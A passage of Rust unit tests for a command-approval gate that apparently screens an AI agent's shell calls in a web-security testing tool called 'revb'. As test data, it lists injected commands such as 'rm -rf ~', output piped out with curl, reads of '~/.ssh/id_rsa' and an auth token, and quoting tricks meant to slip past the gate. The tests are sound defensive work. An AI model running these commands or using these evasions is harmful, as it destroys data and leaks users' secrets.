            Some("shell_http")
        );
        assert_eq!(
            matched_risky_tool(&bash("curl https://example.com/")),
            Some("shell_http")
        );
        assert_eq!(
            matched_risky_tool(&bash("wget -qO- https://example.com")),
            Some("shell_http")
        );
    }

    #[test]
    fn catches_curl_inside_loops_subshells_and_pipes() {
        assert_eq!(
            matched_risky_tool(&bash(
                "for i in $(seq 1 3); do c=$(curl -s http://x.io/); done"
            )),
            Some("shell_http")
        );
        assert_eq!(
            matched_risky_tool(&bash("echo hi && curl http://x.io")),
            Some("shell_http")
        );
    }

    #[test]
    fn catches_inline_python_and_node_http_scripts() {
        assert_eq!(
            matched_risky_tool(&bash(
                "python3 -c \"import requests; requests.post('http://x.io')\""
            )),
            Some("shell_http")
        );
        assert_eq!(
            matched_risky_tool(&bash("node -e \"fetch('http://x.io',{method:'POST'})\"")),
            Some("shell_http")
        );
    }

    #[test]
    fn command_with_curl_only_as_argument_is_not_risky() {
        assert_eq!(matched_risky_tool(&bash("grep -rn curl src/")), None);
        assert_eq!(matched_risky_tool(&bash("git status")), None);
        assert_eq!(matched_risky_tool(&bash("cat curl-notes.md")), None);
    }

    #[test]
    fn gated_so_uses_allow_once_session_key_and_shows_target_host() {
        let r = bash("curl -X POST http://localhost:8779/api");
        assert_eq!(gated_tool_name(&r), Some("shell_http"));
        assert_eq!(choose_allow_option(&r), "allow");
        assert_eq!(
            extract_target_host(&r["toolCall"]["rawInput"]),
            Some("localhost:8779".to_owned())
        );
    }

    #[test]
    fn returns_gated_tool_name_regardless_of_method() {
        assert_eq!(
            gated_tool_name(&req_with(
                "x",
                "repeater_send",
                json!({ "modifications": { "method": "GET" } })
            )),
            Some("repeater_send")
        );
        assert_eq!(gated_tool_name(&req("x", "lfi_probe")), Some("lfi_probe"));
        assert_eq!(gated_tool_name(&req("x", "list_requests")), None);
    }

    #[test]
    fn gated_tools_pick_allow_once_so_no_session_rule_remains() {
        assert_eq!(choose_allow_option(&req("x", "intruder_run")), "allow");
        // GET 자동승인이 allow_always면 이후 POST까지 세션 전체가 허용돼 버린다
        assert_eq!(
            choose_allow_option(&req_with(
                "x",
                "repeater_send",
                json!({ "modifications": { "method": "GET" } })
            )),
            "allow"
        );
    }

    #[test]
    fn a_session_grant_leaves_out_a_call_that_asks_for_more() {
        let line = "revb call payload_probe '{}'";
        let tool = |input: Value| session_grant_tool(&req_with("x", line, input)).is_some();
        assert!(tool(json!({ "command": line, "cwd": "/tmp/w" })));
        let more = json!({ "network": { "enabled": true }, "fileSystem": null });
        assert!(!tool(
            json!({ "command": line, "additionalPermissions": more })
        ));
        assert!(!tool(
            json!({ "command": line, "url": "https://example.com" })
        ));
    }

    #[test]
    fn regular_tools_pick_allow_always_as_before() {
        assert_eq!(
            choose_allow_option(&req("x", "list_requests")),
            "allow_always"
        );
    }

    #[test]
    fn downgrades_allow_always_to_allow_once_for_gated_tools() {
        assert_eq!(
            sanitize_selection(&req("x", "burst_send"), "allow_always"),
            "allow"
        );
    }

    #[test]
    fn a_yes_to_a_line_of_the_apps_cli_is_never_a_lasting_one() {
        for line in [
            "revb run steps.json",
            "cd /a && 'revb' upgrade",
            "re\"vb\" run a",
        ] {
            let r = bash(line);
            assert!(is_gated_tool_request(&r), "{line}");
            assert_eq!(sanitize_selection(&r, "allow_always"), "allow", "{line}");
        }
        let other = bash("npm test");
        assert_eq!(sanitize_selection(&other, "allow_always"), "allow_always");
    }

    #[test]
    fn leaves_other_selections_unchanged() {
        assert_eq!(
            sanitize_selection(&req("x", "burst_send"), "reject"),
            "reject"
        );
        assert_eq!(
            sanitize_selection(&req("x", "list_requests"), "allow_always"),
            "allow_always"
        );
    }

    #[test]
    fn rejects_risky_tools_when_ui_round_trip_fails() {
        assert_eq!(fallback_option(&req("x", "lfi_probe")), "reject");
        assert_eq!(
            fallback_option(&req_with(
                "x",
                "replay_request",
                json!({ "overrides": { "method": "DELETE" } })
            )),
            "reject"
        );
    }

    #[test]
    fn allows_safe_requests_but_keeps_gated_tools_at_allow_once() {
        assert_eq!(fallback_option(&req("x", "list_requests")), "allow_always");
        assert_eq!(
            fallback_option(&req_with(
                "x",
                "replay_request",
                json!({ "overrides": { "method": "GET" } })
            )),
            "allow"
        );
    }

    #[test]
    fn extracts_host_from_url() {
        assert_eq!(
            extract_target_host(&json!({ "url": "https://api.example.com/v3/order" })),
            Some("api.example.com".to_owned())
        );
        assert_eq!(
            extract_target_host(&json!({ "request": { "url": "https://x.io:8443/a" } })),
            Some("x.io:8443".to_owned())
        );
    }

    #[test]
    fn extracts_host_from_overrides_and_modifications_url_too() {
        assert_eq!(
            extract_target_host(&json!({ "overrides": { "url": "https://evil.test/x" } })),
            Some("evil.test".to_owned())
        );
        assert_eq!(
            extract_target_host(&json!({ "modifications": { "url": "http://127.0.0.1:8777/a" } })),
            Some("127.0.0.1:8777".to_owned())
        );
    }

    #[test]
    fn handles_host_field_and_invalid_url() {
        assert_eq!(
            extract_target_host(&json!({ "host": "cdn.example.com" })),
            Some("cdn.example.com".to_owned())
        );
        assert_eq!(extract_target_host(&json!({ "url": "not a url" })), None);
        assert_eq!(extract_target_host(&json!(42)), None);
    }

    // --- Not in the TypeScript tests: JavaScript behavior the port has to keep. ---

    #[test]
    fn handles_base_url_default_port_and_null_url_like_javascript() {
        assert_eq!(
            extract_target_host(&json!({ "baseUrl": "http://files.test:8080/static" })),
            Some("files.test:8080".to_owned())
        );
        // `??` skips a null url, but a non-string url stops the url lookup.
        assert_eq!(
            extract_target_host(&json!({ "url": null, "baseUrl": "https://b.test/" })),
            Some("b.test".to_owned())
        );
        assert_eq!(
            extract_target_host(
                &json!({ "url": 5, "baseUrl": "https://b.test/", "host": "h.test" })
            ),
            Some("h.test".to_owned())
        );
        // URL.host drops the scheme's default port and brackets IPv6.
        assert_eq!(
            extract_target_host(&json!({ "url": "https://a.test:443/x" })),
            Some("a.test".to_owned())
        );
        assert_eq!(
            extract_target_host(&json!({ "url": "http://[::1]:9000/x" })),
            Some("[::1]:9000".to_owned())
        );
        // A URL with no authority has an empty host, not a missing one.
        assert_eq!(
            extract_target_host(&json!({ "url": "mailto:a@b.test" })),
            Some(String::new())
        );
        // A bad url wins over a usable host field.
        assert_eq!(
            extract_target_host(&json!({ "url": "nope", "host": "h.test" })),
            None
        );
    }

    #[test]
    fn url_in_command_ends_at_quotes_and_parens() {
        assert_eq!(
            extract_target_host(&json!({ "command": "c=$(curl -s 'https://q.test:8443/a b')" })),
            Some("q.test:8443".to_owned())
        );
        assert_eq!(
            extract_target_host(&json!({ "command": "echo $(curl http://p.test/)" })),
            Some("p.test".to_owned())
        );
        // The host the program gets, not the text up to the first quote.
        assert_eq!(
            extract_target_host(&json!({ "command": "curl http://p''.test/" })),
            Some("p.test".to_owned())
        );
        assert_eq!(extract_target_host(&json!({ "command": "ls -la" })), None);
        assert_eq!(extract_target_host(&json!({ "command": 7 })), None);
    }

    #[test]
    fn top_level_null_method_shadows_wrapper_and_array_input_is_ignored() {
        assert_eq!(
            extract_method(&json!({ "method": null, "request": { "method": "GET" } })),
            None
        );
        assert_eq!(extract_method(&json!({ "method": 1 })), None);
        assert_eq!(extract_method(&json!(["method"])), None);
        assert_eq!(extract_method(&json!({ "request": ["method"] })), None);
        assert_eq!(extract_method(&json!("method")), None);
    }

    #[test]
    fn shell_http_check_looks_at_command_position_and_line_boundaries() {
        for command in [
            "curl",
            "sudo curl -I https://a.test",
            "env  wget x",
            "ls; nc -l 80",
            "a | ncat b 1",
            "echo `http :8080`",
            "(https example.test)",
            "echo ok\ncurl http://a.test",
            "echo ok\r\n  xh get a.test",
            "echo ok\u{2028}curl a.test",
            "curl\u{FEFF}-s a.test",
            "node script.js && bun -e 'await fetch(u)'",
            "deno eval \"axios.get(u)\"",
            "python -c 'import urllib.request'",
            "node -e \"https.request(u)\"",
            "a\rcurl x",
            "curl\u{2029}",
            // `\b` is ASCII-only in JavaScript: "é" is not a word character.
            "node\u{e9} fetch",
            "node -e '\u{e9}fetch'",
        ] {
            assert!(is_shell_http_command(command), "{command:?}");
        }
        for command in [
            "",
            "curling",
            "echo curl",
            "mycurl http://a.test",
            "curl-config --version",
            "sudo -u root curl a.test",
            "nc\u{85}-l",
            "node build.js",
            "python3 fetcher.py",
            "node -e 'x()' ; echo fetch",
            "pythonx -c 'requests.get(u)'",
            "nodefetch",
            "node -e \"require('https').request(u)\"",
        ] {
            assert!(!is_shell_http_command(command), "{command:?}");
        }
    }

    #[test]
    fn haystack_is_lowercase_and_missing_fields_are_empty_strings() {
        assert_eq!(
            tool_haystack(&req("X__Intruder_Run", "Title")),
            "x__intruder_run title"
        );
        assert_eq!(
            tool_haystack(&json!({ "toolCall": { "title": "T" } })),
            " t"
        );
        assert_eq!(tool_haystack(&json!({})), " ");
        assert_eq!(tool_haystack(&json!({ "toolCall": null })), " ");
        assert_eq!(
            matched_risky_tool(&req("x", "Running BURST_SEND now")),
            Some("burst_send")
        );
    }

    #[test]
    fn non_string_title_cannot_hide_risky_tool_name() {
        let r = json!({
            "options": acp_options(),
            "toolCall": { "toolCallId": 7, "title": ["intruder_run"] }
        });
        assert_eq!(matched_risky_tool(&r), Some("intruder_run"));
        assert_eq!(fallback_option(&r), "reject");
    }

    // Expected values are what the TypeScript prints for the same JSON (run with bun).
    #[test]
    fn non_string_fields_enter_haystack_via_javascript_string_conversion() {
        let hay = |tool_call: Value| tool_haystack(&json!({ "toolCall": tool_call }));
        assert_eq!(
            hay(json!({ "toolCallId": 7, "title": ["intruder_run"] })),
            "7 intruder_run"
        );
        assert_eq!(
            hay(json!({ "toolCallId": 1.5, "title": [1, [2, "burst_send"], null] })),
            "1.5 1,2,burst_send,"
        );
        assert_eq!(
            hay(json!({ "toolCallId": [null, "a"], "title": [] })),
            ",a "
        );
        assert_eq!(hay(json!({ "toolCallId": null, "title": false })), " false");
        assert_eq!(hay(json!({ "toolCallId": 1e21, "title": 0 })), "1e+21 0");
        assert_eq!(
            hay(json!({ "toolCallId": -0.0, "title": 123456789012345680000.0 })),
            "0 123456789012345680000"
        );
        assert_eq!(
            hay(json!({ "toolCallId": 0.000001, "title": 1e-7 })),
            "0.000001 1e-7"
        );
        // An object prints as "[object Object]", so a tool id inside it is not seen.
        let r = json!({
            "options": acp_options(),
            "toolCall": { "toolCallId": true, "title": { "a": "intruder_run" } }
        });
        assert_eq!(tool_haystack(&r), "true [object object]");
        assert_eq!(matched_risky_tool(&r), None);
        assert_eq!(gated_tool_name(&r), None);
        assert_eq!(fallback_option(&r), "allow_always");
    }

    #[test]
    fn missing_or_broken_options_return_empty_or_first_option_without_panic() {
        for broken in [
            json!(null),
            json!("x"),
            json!({}),
            json!({ "options": null }),
            json!({ "options": [] }),
            json!({ "options": [null, 3, {}] }),
        ] {
            assert_eq!(find_reject_option(&broken), "", "{broken}");
            assert_eq!(choose_allow_option(&broken), "", "{broken}");
            assert_eq!(fallback_option(&broken), "", "{broken}");
            assert_eq!(sanitize_selection(&broken, "pick"), "pick", "{broken}");
        }
        // No reject/allow kind: the first option stands in.
        let only = json!({ "options": [{ "kind": "other", "optionId": "first" }] });
        assert_eq!(find_reject_option(&only), "first");
        assert_eq!(choose_allow_option(&only), "first");
    }

    #[test]
    fn picks_other_allow_prefixed_option_when_preferred_option_id_empty() {
        let r = json!({
            "toolCall": { "toolCallId": "x", "title": "list_requests" },
            "options": [
                { "kind": "allow_always", "optionId": "" },
                { "kind": "allow_once", "optionId": "once" }
            ]
        });
        // The first allow* option is the empty one, so the first option's id wins: "".
        assert_eq!(choose_allow_option(&r), "");
        let r = json!({
            "toolCall": { "toolCallId": "x", "title": "intruder_run" },
            "options": [
                { "kind": "allow_always", "optionId": "always" },
                { "kind": "reject_once", "optionId": "no" }
            ]
        });
        // Gated, no allow_once: falls back to the first allow* option, and an
        // allow_always pick has nothing to be downgraded to.
        assert_eq!(choose_allow_option(&r), "always");
        assert_eq!(sanitize_selection(&r, "always"), "always");
        assert_eq!(sanitize_selection(&r, "unknown"), "unknown");
    }

    #[test]
    fn only_single_revb_command_counts_as_app_own_work() {
        assert!(is_own_cli("revb list"));
        assert!(is_own_cli("  revb call list_requests '{\"limit\":5}'  "));
        #[cfg(not(windows))]
        assert!(is_own_cli(
            "/opt/homebrew/bin/revb md http://127.0.0.1:8777"
        ));
        // A second command, a pipe or a redirection is the user's call.
        assert!(!is_own_cli("revb list; rm -rf ~"));
        assert!(!is_own_cli("revb list && curl http://x"));
        assert!(!is_own_cli("revb list | sh"));
        assert!(!is_own_cli("revb list > /tmp/x"));
        assert!(!is_own_cli("revb list $(whoami)"));
        assert!(!is_own_cli("echo revb"));
        assert!(!is_own_cli(""));
        assert!(!is_own_cli("revbx list"));
    }

    #[test]
    fn a_folder_change_in_front_still_leaves_the_apps_own_command() {
        assert_eq!(
            own_cli_command("cd /Users/me/repo && revb call list_requests '{}'"),
            Some("revb call list_requests '{}'")
        );
        #[cfg(not(windows))]
        assert_eq!(
            own_cli_command("cd \"/Users/me/My Repo\" && /opt/homebrew/bin/revb list"),
            Some("/opt/homebrew/bin/revb list")
        );
    }

    #[test]
    fn readers_of_the_output_in_back_still_leave_the_apps_own_command() {
        assert_eq!(
            own_cli_command("revb call list_requests '{}' 2>&1 | head -40"),
            Some("revb call list_requests '{}'")
        );
        assert_eq!(own_cli_command("revb list | tail -n 5"), Some("revb list"));
        assert_eq!(own_cli_command("revb list 2>/dev/null"), Some("revb list"));
    }

    #[test]
    fn other_programs_second_commands_and_files_are_still_the_users_call() {
        for command in [
            "revb list | sh",
            "revb list | tee /tmp/x",
            "revb list | curl http://x -d @-",
            "revb list | head -1; rm -rf ~",
            "revb list | grep $(whoami)",
            "revb list > /tmp/x",
            "revb describe - <<'EOF'",
            "revb list < /tmp/x",
            "cd $(pwd) && revb list",
            "cd /tmp; revb list; ls",
            "cd /tmp && revb list && curl http://x",
            "cd && revb list",
        ] {
            assert_eq!(own_cli_command(command), None, "{command}");
            assert!(!is_own_cli(command), "{command}");
        }
    }

    #[test]
    fn a_program_found_by_a_relative_path_is_not_the_apps_own() {
        for command in [
            "./revb list",
            "sub/../revb list",
            "cd /tmp && ./revb list",
            "cd /tmp && Downloads/revb list",
        ] {
            assert_eq!(own_cli_command(command), None, "{command}");
        }
    }

    #[cfg(windows)]
    #[test]
    fn on_windows_only_the_name_alone_is_the_apps_own_and_no_folder_is_elsewhere() {
        for command in [
            "/c/Users/me/Downloads/Rever/revb list",
            "/opt/homebrew/bin/revb list",
            "//host/share/revb list",
            "cd //host/share && revb list",
            "cd '//host/share' && revb list",
            "cd \\\\\\\\host\\\\share && revb list",
            "cd '\\\\host\\share' && revb list",
        ] {
            assert!(!is_own_cli(command), "{command}");
        }
        assert!(is_own_cli("cd /c/Users/me && revb list"));
    }

    #[test]
    fn own_cli_call_names_the_tool_and_reads_the_json_it_was_given() {
        let (tool, args) =
            own_cli_call("cd /repo && revb call finding_add '{\"title\":\"X\"}' 2>&1 | head")
                .expect("one revb call");
        assert_eq!(tool, "finding_add");
        assert_eq!(args, Some(serde_json::json!({ "title": "X" })));
    }

    #[test]
    fn own_cli_call_has_no_arguments_for_flag_style_or_other_commands() {
        assert_eq!(
            own_cli_call("revb call list_requests --limit 5"),
            Some(("list_requests".to_owned(), None))
        );
        assert_eq!(own_cli_call("revb list"), None);
        assert_eq!(own_cli_call("ls"), None);
    }

    #[test]
    fn a_line_of_revb_commands_echoes_and_a_cd_is_the_apps_own_work() {
        for command in [
            "revb describe ui_crawl; echo ------; revb describe finding_add",
            "revb call finding_list '{}' && revb call list_requests",
            "cd /repo; revb list",
            "revb list;",
        ] {
            assert!(is_own_cli(command), "{command}");
        }
    }

    #[test]
    fn a_line_with_anything_else_in_it_is_still_the_users_call() {
        for command in [
            "revb list; rm -rf ~",
            "revb describe a; ls",
            "echo $(whoami); revb list",
            "echo a > /tmp/x; revb list",
            "revb describe - <<'EOF'; revb list",
        ] {
            assert!(!is_own_cli(command), "{command}");
        }
    }

    #[test]
    fn own_cli_calls_reads_every_call_on_the_line() {
        let calls = own_cli_calls(
            "echo ---; revb call finding_add '{\"title\":\"A\"}'; revb call list_requests '{}' | head -3",
        );
        assert_eq!(
            calls
                .iter()
                .map(|(tool, _)| tool.as_str())
                .collect::<Vec<_>>(),
            ["finding_add", "list_requests"]
        );
        assert_eq!(calls[0].1, Some(serde_json::json!({ "title": "A" })));
        assert!(own_cli_calls("revb describe finding_add; revb list").is_empty());
    }

    #[test]
    fn a_finding_with_line_breaks_in_its_body_is_the_apps_own_work() {
        let command = "revb call finding_add '{\"title\":\"X\",\"body\":\"- first\\n- second; with a | in it\"}'\n";
        assert!(is_own_cli(command));
        assert_eq!(
            own_cli_calls(command),
            [(
                "finding_add".to_owned(),
                Some(serde_json::json!({
                    "title": "X",
                    "body": "- first\n- second; with a | in it"
                }))
            )]
        );
        assert_eq!(
            own_cli_command("revb call x '{\"q\":\"a|b\"}' | head -3"),
            Some("revb call x '{\"q\":\"a|b\"}'")
        );
    }

    #[test]
    fn double_quoted_json_is_read_unless_the_shell_would_change_it() {
        assert_eq!(
            own_cli_call("revb call finding_add \"{\\\"title\\\":\\\"X\\\"}\""),
            Some((
                "finding_add".to_owned(),
                Some(serde_json::json!({ "title": "X" }))
            ))
        );
        assert!(
            !is_own_cli("revb call x \"{\\\"a\\\":\\\"$(whoami)\\\"}\""),
            "a $ in double quotes"
        );
        assert!(
            !is_own_cli("revb describe \"`id`\""),
            "a backtick in double quotes"
        );
        // Inside single quotes the shell leaves those alone too.
        assert!(is_own_cli("revb call x '{\"a\":\"$(whoami)\"}'"));
    }

    #[test]
    fn a_command_after_a_closing_quote_or_an_open_quote_is_the_users_call() {
        for command in [
            "revb call x '{}'\nrm -rf ~",
            "revb call x '{}'; rm -rf ~",
            "revb call x 'a''; rm -rf ~' ; ls",
            "revb describe '{\"a\":\"b",
            "echo 'unterminated; revb list",
        ] {
            assert!(!is_own_cli(command), "{command:?}");
        }
    }

    #[test]
    fn an_escaped_quote_outside_quotes_does_not_open_a_quote() {
        // To the shell `\';` is a literal quote and then a separator, so `rm` would run.
        // Read as a quote that stays open until the next one, the line would pass.
        let command = "revb describe \\'; rm -rf ~ ; echo \\'; revb list";
        assert!(!is_own_cli(command));
        // In a word it is only a character.
        assert!(is_own_cli("revb call x --text a\\'b"));
    }

    #[test]
    fn a_reader_may_take_a_quoted_program_or_plain_options() {
        for command in [
            "revb call raw_http '{}' | jq -c '[.sent, .status, .headers[\"content-type\"]]'",
            "revb call list_requests '{}' | jq -r '.[] | select(.url | contains(\"/api/orders\")) | [.requestId] | @tsv'",
            "revb call list_requests '{}' | grep -B3 -A3 '/api/orders\"' | head -60",
            "revb call list_requests '{}' | jq -r '.[].url' | sort -u",
            "revb call list_requests '{}' | grep -e '\"url\"' -e '\"method\"'",
            "revb call path_probe '{}' | jq '.interesting | length'",
        ] {
            assert!(is_own_cli(command), "{command}");
        }
    }

    #[test]
    fn a_reader_takes_known_options_their_values_and_one_pattern() {
        for reader in [
            "head",
            "head -40",
            "head -n 20",
            "head -n20 2>/dev/null",
            "head -c 4000",
            "tail -n +2",
            "wc -l",
            "sort -k 2",
            "sort -t ',' -rnk2,2",
            "sort -u",
            "sort | uniq -c | sort -rn | head -20",
            "uniq -f 1",
            "cut -d ',' -f 1,3",
            "cut -d' ' -f2-",
            "cut -c1-200",
            "grep -i order",
            "grep -oE '\"url\":\"[^\"]*\"'",
            "grep -A 3 -B3 -C2 -m 5 '^$'",
            "grep -iC10 order",
            "grep -v -e a -e '-b'",
            "jq",
            "jq length",
            "jq '.requests[] | .url' -r",
            "jq -sc 'map(.environment)'",
            "jq \\\n  -r '.[0]'",
        ] {
            let line = format!("revb call list_requests '{{}}' | {reader}");
            assert!(is_own_cli(&line), "{line}");
        }
    }

    #[test]
    fn a_reader_reads_the_pipe_and_no_file() {
        for reader in [
            "head -c 4000 '/Users/x/.ssh/id_rsa'",
            "head -n 99 id_rsa",
            "head -n 9 -",
            "tail id_rsa",
            "tail -f",
            "wc -l id_rsa",
            "wc --files0-from=list",
            "sort id_rsa",
            "uniq id_rsa",
            "cut -c1-99 id_rsa",
            "grep x id_rsa",
            "grep -e x id_rsa",
            "grep -ie x id_rsa",
            "grep -f id_rsa",
            "grep -vf id_rsa",
            "grep -r x",
            "grep -R x",
            "grep --file=id_rsa",
            // A `grep` that stops at its pattern takes what follows for files.
            "grep x -A id_rsa",
            // The `grep` of macOS 12 reads this as the pattern 3 and a file.
            "grep -C 3 id_rsa",
            "grep -C 3",
            "grep -iC 3 -e x",
            // A digit alone is a folder depth to ugrep.
            "grep -1 x",
            "grep -9 -e x",
            "grep -i3 x",
            "grep -l2e x",
            "grep -12 x",
            "jq . secrets.json",
            "jq -f program",
            "jq -rf program",
            "jq -L folder .",
            "jq -n --rawfile a '/a/id_rsa' '$a'",
            "jq -n --slurpfile a '/a/b.json' '$a'",
        ] {
            let line = format!("cd /a && revb list | {reader}");
            assert!(!is_own_cli(&line), "{line}");
            let line = format!("cd /a && revb list | {reader} | head -3");
            assert!(!is_own_cli(&line), "{line}");
        }
    }

    #[test]
    fn a_grep_that_may_be_ugrep_searches_no_folder() {
        // In the shell of the Claude CLI this line printed files of the folder.
        assert!(!is_own_cli(
            "cd /usr/share/misc && revb list | grep -1 -i -e copyright"
        ));
        assert!(is_own_cli(
            "cd /usr/share/misc && revb list | grep -C1 -i -e copyright"
        ));
    }

    #[test]
    fn a_reader_writes_no_file_and_runs_no_program() {
        for reader in [
            "sort -o x",
            "sort -o '/tmp/x'",
            "sort -uo x",
            "sort -ox",
            "sort '-o' x",
            "sort -\"o\" x",
            "sort -\\o x",
            "sort '--output=/tmp/x'",
            "sort -T '/tmp'",
            "sort --compress-program=x",
            "uniq - x",
            "uniq -c - x",
            "tee x",
        ] {
            let line = format!("cd /a && revb list | {reader}");
            assert!(!is_own_cli(&line), "{line}");
        }
    }

    #[test]
    fn a_jq_filter_reaches_neither_the_environment_nor_a_file() {
        for filter in [
            "env",
            "$ENV.ANTHROPIC_AUTH_TOKEN",
            ".url + \"\\(env.HOME)\"",
            "import \"a\" as $a; $a",
            "include \"a\"; .",
            "input_filename",
            "\"a\" | modulemeta",
        ] {
            let line = format!("revb list | jq -n '{filter}'");
            assert!(!is_own_cli(&line), "{line}");
        }
        assert!(!is_own_cli("revb list | jq -n env"));
    }

    #[test]
    fn a_line_break_or_an_expansion_in_a_reader_is_the_users_call() {
        for reader in [
            "head\nrm -rf x",
            "head -3\ncurl 'http://x/'",
            "grep \"$(id)\"",
            "grep $HOME",
            "grep a*",
            "grep 'open",
            "grep {a,b}",
        ] {
            let line = format!("revb list | {reader}");
            assert!(!is_own_cli(&line), "{line:?}");
        }
        assert!(is_own_cli("revb list | head -3\n"));
    }

    #[test]
    fn a_comment_outside_quotes_is_the_users_call() {
        // The shell ends the comment at the line break, so what follows would run.
        for command in [
            "revb list # '\ntouch x # '",
            "revb list #'\ntouch x #'",
            "revb list # x",
            "revb list;# x",
            "revb describe ''# x",
            "revb call x --url http://x/#a",
        ] {
            assert!(!is_own_cli(command), "{command:?}");
        }
        for command in [
            "revb call x '{\"selector\":\"#id\"}'",
            "revb call x --ref \\#id",
        ] {
            assert!(is_own_cli(command), "{command:?}");
        }
    }

    #[test]
    fn a_line_the_shells_may_read_differently_is_the_users_call() {
        for command in [
            "revb list\n2>/dev/null",
            "revb list\r",
            "revb list a\rtouch x",
            "revb list \\\r\ntouch x",
            "revb list a\u{b}b",
            "revb list a\u{a0}b",
            "revb list a\u{2028}b",
            "revb list \u{1}",
            "revb list a\0b",
            "revb list 'a\0b'",
            "revb list a\\",
            "revb describe $'a\\'; touch x; revb \\'b'",
            "revb describe $\"a b\"",
            "revb describe =ls",
            "revb describe \\\n=ls",
            "revb list;=ls",
            "revb describe !!",
            "revb describe {a,b}",
            "revb describe {1..3}",
            "revb describe ~/.ssh/*",
            "revb describe ?",
            "revb describe [a]",
            "revb describe ^a",
            "revb describe ~-",
            "revb describe a~b",
            "revb describe ''~",
            "revb list &&",
            "revb list; ;",
            "revb list 2>&1>/dev/null",
        ] {
            assert!(!is_own_cli(command), "{command:?}");
        }
    }

    #[test]
    fn ordinary_revb_lines_stay_the_apps_own_work() {
        for command in [
            "revb call list_requests --host api.example.com --methodOrType Fetch --limit 20",
            "revb call browser_wait_for --url /order/ --text=Paid",
            "revb call browser_tabs {}",
            "revb call x --text \"it's 100% done, really!\"",
            "revb call x --text '=ls * ? [a] {a,b} ^ ! $HOME'",
            "revb call x \\\n  '{}' \\\n  | head -3",
            "\n cd ~/repo && revb\tlist 2>/dev/null\n",
            "cd ~; revb list",
            "revb call x --text \u{ac00}\u{b098}",
        ] {
            assert!(is_own_cli(command), "{command:?}");
        }
    }

    #[test]
    fn own_cli_command_is_the_revb_command_of_a_line_that_has_exactly_one() {
        assert_eq!(own_cli_command("cd /repo; revb list"), Some("revb list"));
        assert_eq!(own_cli_command("revb describe a; revb describe b"), None);
    }

    #[test]
    fn the_lines_the_prompts_teach_run_without_asking() {
        for command in [
            // The guide in the system prompt and the two texts a scan answers with.
            "revb list",
            "revb describe browser_click",
            "revb skill",
            "revb call browser_click '{\"key\":\"value\"}'",
            "revb call browser_snapshot '{\"tab\":3}'",
            "cd /a && revb call list_requests '{}' 2>&1 | grep -C3 'token'",
            // `revb skill`, apart from its code blocks: those have a test in revb.
            "revb call browser_tabs --action list",
            "revb call browser_tabs --action close --tab t3",
            "revb call browser_snapshot --tab 0 --markdown=false",
            "revb call browser_wait_for --url /order/ --text Paid",
            "revb call wait_for_request --path /api/orders --method POST --since 1766400000001",
            "revb call browser_hand_off --tab t3 --reason \"Sign in to your bank\"",
            "revb call browser_click_selector --selector 'role=button[name=\"Save\"]'",
            "revb --help",
            // As models write them.
            "revb call finding_add '{\"title\":\"it'\\''s open\",\"body\":\"a\\nb \\\"c\\\" \\u00e9\"}'",
            "revb call browser_evaluate '{\"expression\":\"document.querySelector('\\''a'\\'').href\"}'",
            "revb call browser_type \"{\\\"ref\\\":\\\"r3\\\",\\\"text\\\":\\\"it's\\\"}\"",
            "revb call list_requests '{\n  \"limit\": 5\n}' | jq -r '.[].url' | sort -u | head -20",
            "revb call list_requests",
        ] {
            assert!(is_own_cli(command), "{command}");
            assert_eq!(matched_risky_tool(&bash(command)), None, "{command}");
        }
    }

    #[test]
    fn a_subcommand_that_is_not_listed_is_the_users_call() {
        for command in [
            "revb run steps.json",
            "revb run --last steps.json",
            "revb run -",
            "revb run",
            "revb eval page.js",
            "revb eval -",
            "revb install",
            "revb install --dry-run",
            "revb uninstall",
            "revb upgrade",
            "revb some-new-command",
            "/opt/homebrew/bin/revb run steps.json",
            "cd /tmp && revb run steps.json",
            "revb list; revb eval page.js | head -3",
            // revb drops this word wherever it stands.
            "revb --no-launch run steps.json",
            "revb 'run' steps.json",
            "revb r\\un steps.json",
            "revb ''eval page.js",
            "revb '' run steps.json",
        ] {
            assert!(!is_own_cli(command), "{command}");
        }
        for command in [
            "revb",
            "revb --no-launch list",
            "revb --list",
            "revb endpoint",
            "revb skill --full | head -40",
            "revb md https://example.org",
        ] {
            assert!(is_own_cli(command), "{command}");
        }
    }

    #[test]
    fn a_risky_tool_is_matched_by_the_word_the_shell_hands_over() {
        for name in [
            "payload_probe",
            "'payload_probe'",
            "payload''_probe",
            "pay\"load_\"probe",
            "payload\\_probe",
            "payload\\\n_probe",
            "--no-launch payload\\_probe",
        ] {
            let r = bash(&format!("revb call {name} '{{}}'"));
            assert_eq!(matched_risky_tool(&r), Some("payload_probe"), "{name}");
            // One approval must not cover the rest of the session either.
            assert_eq!(gated_tool_name(&r), Some("payload_probe"), "{name}");
            assert_eq!(choose_allow_option(&r), "allow", "{name}");
        }
    }

    #[test]
    fn a_risky_tool_is_matched_inside_the_steps_of_a_call() {
        for argument in [
            r#"'{"steps":[{"tool":"repeater_send","input":{"method":"GET"}}]}'"#,
            r#"'{"steps":[{"tool":"repeater\u005Fsend","input":{"method":"GET"}}]}'"#,
            r#"--steps='[{"tool":"\u0072epeater_send"}]'"#,
        ] {
            let r = bash(&format!("revb call run_steps {argument}"));
            assert_eq!(matched_risky_tool(&r), Some("repeater_send"), "{argument}");
        }
        let r = bash(r#"revb call run_steps '{"steps":[{"tool":"browser_snapshot"}]}'"#);
        assert_eq!(matched_risky_tool(&r), None);
    }

    #[test]
    fn a_replay_in_a_command_is_risky_whatever_stands_beside_the_command() {
        let command = "revb call replay\\_request '{\"overrides\":{\"method\":\"POST\"}}'";
        assert_eq!(matched_risky_tool(&bash(command)), Some("replay_request"));
        // The method of the call is in the command, not in the input of the shell.
        let r = req_with(
            "toolu_1",
            command,
            json!({ "command": command, "method": "GET" }),
        );
        assert_eq!(matched_risky_tool(&r), Some("replay_request"));
    }

    #[test]
    fn a_call_is_read_with_the_argument_revb_gets() {
        for (argument, args) in [
            ("", json!({})),
            ("'{\"tab\":2}'", json!({ "tab": 2 })),
            ("--no-launch '{\"tab\":2}'", json!({ "tab": 2 })),
            ("'{\"text\":\"it'\\''s\"}'", json!({ "text": "it's" })),
            (
                "'{\"tab\":2,\"a\":\"'\\\",\\\"host\\\":\\\"bank'\"}'",
                json!({ "tab": 2, "a": "", "host": "bank" }),
            ),
            // revb takes the last of two equal keys, however they are written.
            ("'{\"tab\":2,\"tab\":3}'", json!({ "tab": 3 })),
            ("'{\"tab\":2,\"t\\u0061b\":3}'", json!({ "tab": 3 })),
        ] {
            assert_eq!(
                own_cli_calls(&format!("revb call list_endpoints {argument}")),
                [("list_endpoints".to_owned(), Some(args))],
                "{argument}"
            );
        }
    }

    #[test]
    fn a_call_whose_argument_cannot_be_read_is_the_users_call() {
        for argument in [
            "'{\"tab\":2'",
